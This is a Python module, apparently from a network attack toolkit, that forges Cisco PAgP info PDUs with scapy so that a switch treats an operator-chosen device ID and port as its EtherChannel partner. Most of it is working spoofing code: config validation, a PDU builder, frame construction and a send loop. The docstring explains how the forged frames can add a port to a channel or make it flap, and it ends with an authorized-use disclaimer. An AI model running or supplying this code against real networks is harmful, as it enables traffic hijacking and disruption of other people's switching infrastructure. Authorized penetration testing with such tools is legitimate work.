"""PAgP spoofing: send Port Aggregation Protocol info PDUs that present a chosen device as a partner.

PAgP is Cisco's EtherChannel negotiation protocol. Each side of an aggregating link sends info PDUs
to 01:00:0c:cc:cc:cc, and in each PDU it describes itself (its device ID, port ifindex, group
capability and group ifindex) and the partner it believes it has. A switch that accepts a PDU whose
sender claims a device ID and port it trusts can add the port to a channel with that identity, or
flap the channel while it reconciles two different partners.

This module sends info PDUs from the operator's port. The sender fields present the device ID and
port the operator chooses, as the partner the switch should see. It does not form a channel, does not
send flush PDUs, and does not check whether the switch accepts the PDU. The effect is observed on the
switch: its EtherChannel state and the aggregation group membership.

Frame layout (Cisco, as read from the Wireshark PAgP dissector): Ethernet 802.3 to 01:00:0c:cc:cc:cc,
LLC AA AA 03, SNAP OUI 00:00:0c with protocol 0x0104, then the 46-octet info PDU with no TLVs: version,
flags, local device ID (6), local learn capability, local port priority, local sent port ifindex (4),
local group capability (4), local group ifindex (4), partner device ID (6), partner learn capability,
partner port priority, partner sent port ifindex (4), partner group capability (4), partner group
ifindex (4), partner count (2), number of TLVs (2).

Values the source did not give, and that are set here as module choices, not verified against a
device: the version octet (1), the learn capability (1), the local port priority (128), and the
partner's learn capability and priority (0).

Intended only for networks you own or are explicitly authorized to test.
"""

from __future__ import annotations

import struct
import threading
from collections.abc import Callable
from dataclasses import dataclass, replace
from typing import Any

from scapy.all import Dot3, Raw, sendp
from scapy.layers.l2 import LLC, SNAP
from scapy.packet import Packet

from macabre.attacks.common import Runner, normalize_unicast_mac, read_interface_mac, run_command

PAGP_DEST_MAC = "01:00:0c:cc:cc:cc"
PAGP_SNAP_OUI = 0x00000C
PAGP_SNAP_PID = 0x0104
INFO_PDU = 0x01  # the Wireshark dissector also names a flush PDU (2); this module sends info PDUs only
PAGP_VERSION = 0x01              # module choice, not verified
LEARN_CAPABILITY = 0x01          # module choice, not verified
LOCAL_PORT_PRIORITY = 128        # module choice, not verified
PARTNER_LEARN_CAPABILITY = 0x00  # module choice, not verified
PARTNER_PORT_PRIORITY = 0x00     # module choice, not verified
PDU_LENGTH = 46                  # fixed fields, no TLVs
MAX_FLAGS = 0x07
MAX_COUNT = 20
MAX_INTERVAL_SECONDS = 10.0
MAX_U32 = 0xFFFFFFFF
ZERO_MAC = "00:00:00:00:00:00"


@dataclass(frozen=True)
class PagpSpoofConfig:
    iface: str                        # operator interface, on the link under test
    impersonated_mac: str             # device ID to present as the sender's identity (required)
    impersonated_ifindex: int         # port ifindex to present as the sender's port (required)
    group_capability: int = 1         # group capability, 32-bit; module choice
    group_ifindex: int = 1            # group ifindex, 32-bit
    partner_mac: str = ZERO_MAC       # device ID of the partner the sender claims to see (switch, or zero)
    partner_ifindex: int = 0          # partner port ifindex the sender claims
    flags: int = 0x06                 # bit 1 auto mode, bit 2 consistent state; module choice
    source_mac: str = ""              # Ethernet source; empty = this interface's MAC
    count: int = 3                    # info PDUs to send
    interval: float = 1.0             # seconds between PDUs
    dry_run: bool = False             # build PDUs but do not send them

    def __post_init__(self) -> None:
        normalize_unicast_mac(self.impersonated_mac)
        if not 0 <= self.impersonated_ifindex <= MAX_U32:
            raise ValueError("The impersonated ifindex must be a 32-bit value.")
        if not 0 <= self.group_capability <= MAX_U32 or not 0 <= self.group_ifindex <= MAX_U32:
            raise ValueError("The group capability and group ifindex must be 32-bit values.")
        if self.partner_mac != ZERO_MAC:
            normalize_unicast_mac(self.partner_mac)
        if not 0 <= self.partner_ifindex <= MAX_U32:
            raise ValueError("The partner ifindex must be a 32-bit value.")
        if not 0 <= self.flags <= MAX_FLAGS:
            raise ValueError("The flags must be between 0 and 7.")
        if self.source_mac:
            normalize_unicast_mac(self.source_mac)
        if not 1 <= self.count <= MAX_COUNT:
            raise ValueError(f"The count must be between 1 and {MAX_COUNT}.")
        if not 0 < self.interval <= MAX_INTERVAL_SECONDS:
            raise ValueError(f"The interval must be between 0 and {MAX_INTERVAL_SECONDS:g} seconds.")


@dataclass
class PagpSpoofStats:
    frames: int = 0
    source_mac: str = ""
    status: str = ""


def build_info_pdu(config: PagpSpoofConfig) -> bytes:
    """46-octet PAgP info PDU presenting `impersonated_mac` as the sender."""
    pdu = (
        bytes([PAGP_VERSION, config.flags])
        + bytes.fromhex(config.impersonated_mac.replace(":", ""))
        + bytes([LEARN_CAPABILITY, LOCAL_PORT_PRIORITY])
        + struct.pack(">I", config.impersonated_ifindex)
        + struct.pack(">I", config.group_capability)
        + struct.pack(">I", config.group_ifindex)
        + bytes.fromhex(config.partner_mac.replace(":", ""))
        + bytes([PARTNER_LEARN_CAPABILITY, PARTNER_PORT_PRIORITY])
        + struct.pack(">I", config.partner_ifindex)
        + struct.pack(">I", 0)  # partner group capability
        + struct.pack(">I", 0)  # partner group ifindex
        + struct.pack(">H", 1)  # partner count
        + struct.pack(">H", 0)  # number of TLVs
    )
    assert len(pdu) == PDU_LENGTH, len(pdu)
    return pdu


def build_info_frame(source_mac: str, config: PagpSpoofConfig) -> Packet:
    """802.3 frame with LLC, SNAP and the PAgP info PDU, from `source_mac`."""
    return (
        Dot3(src=normalize_unicast_mac(source_mac), dst=PAGP_DEST_MAC)
        / LLC(dsap=0xAA, ssap=0xAA, ctrl=3)
        / SNAP(OUI=PAGP_SNAP_OUI, code=PAGP_SNAP_PID)
        / Raw(load=build_info_pdu(config))
    )


def run_pagp_spoofing(
    config: PagpSpoofConfig,
    stop_event: threading.Event,
    on_progress: Callable[[PagpSpoofStats], None],
    run: Runner | None = None,
    send: Callable[..., Any] | None = None,
) -> PagpSpoofStats:
    """Send `count` info PDUs presenting the configured sender, unless `stop_event` is set."""
    run = run or run_command
    send = send or sendp
    mac = normalize_unicast_mac(config.source_mac) if config.source_mac else read_interface_mac(config.iface, run)

    if config.dry_run:
        stats = PagpSpoofStats(
            source_mac=mac,
            status=(
                f"Dry run: would send {config.count} PAgP info PDU(s) presenting {config.impersonated_mac} "
                f"port {config.impersonated_ifindex}. Nothing sent."
            ),
        )
        on_progress(replace(stats))
        return stats

    stats = PagpSpoofStats(source_mac=mac)
    while not stop_event.is_set() and stats.frames < config.count:
        send(build_info_frame(mac, config), iface=config.iface, verbose=False)
        stats.frames += 1
        on_progress(replace(stats))
        stop_event.wait(config.interval)
    stats.status = (
        f"Sent {stats.frames} PAgP info PDU(s) presenting {config.impersonated_mac} port "
        f"{config.impersonated_ifindex}. Check the switch's EtherChannel state and group membership."
    )
    on_progress(replace(stats))
    return stats
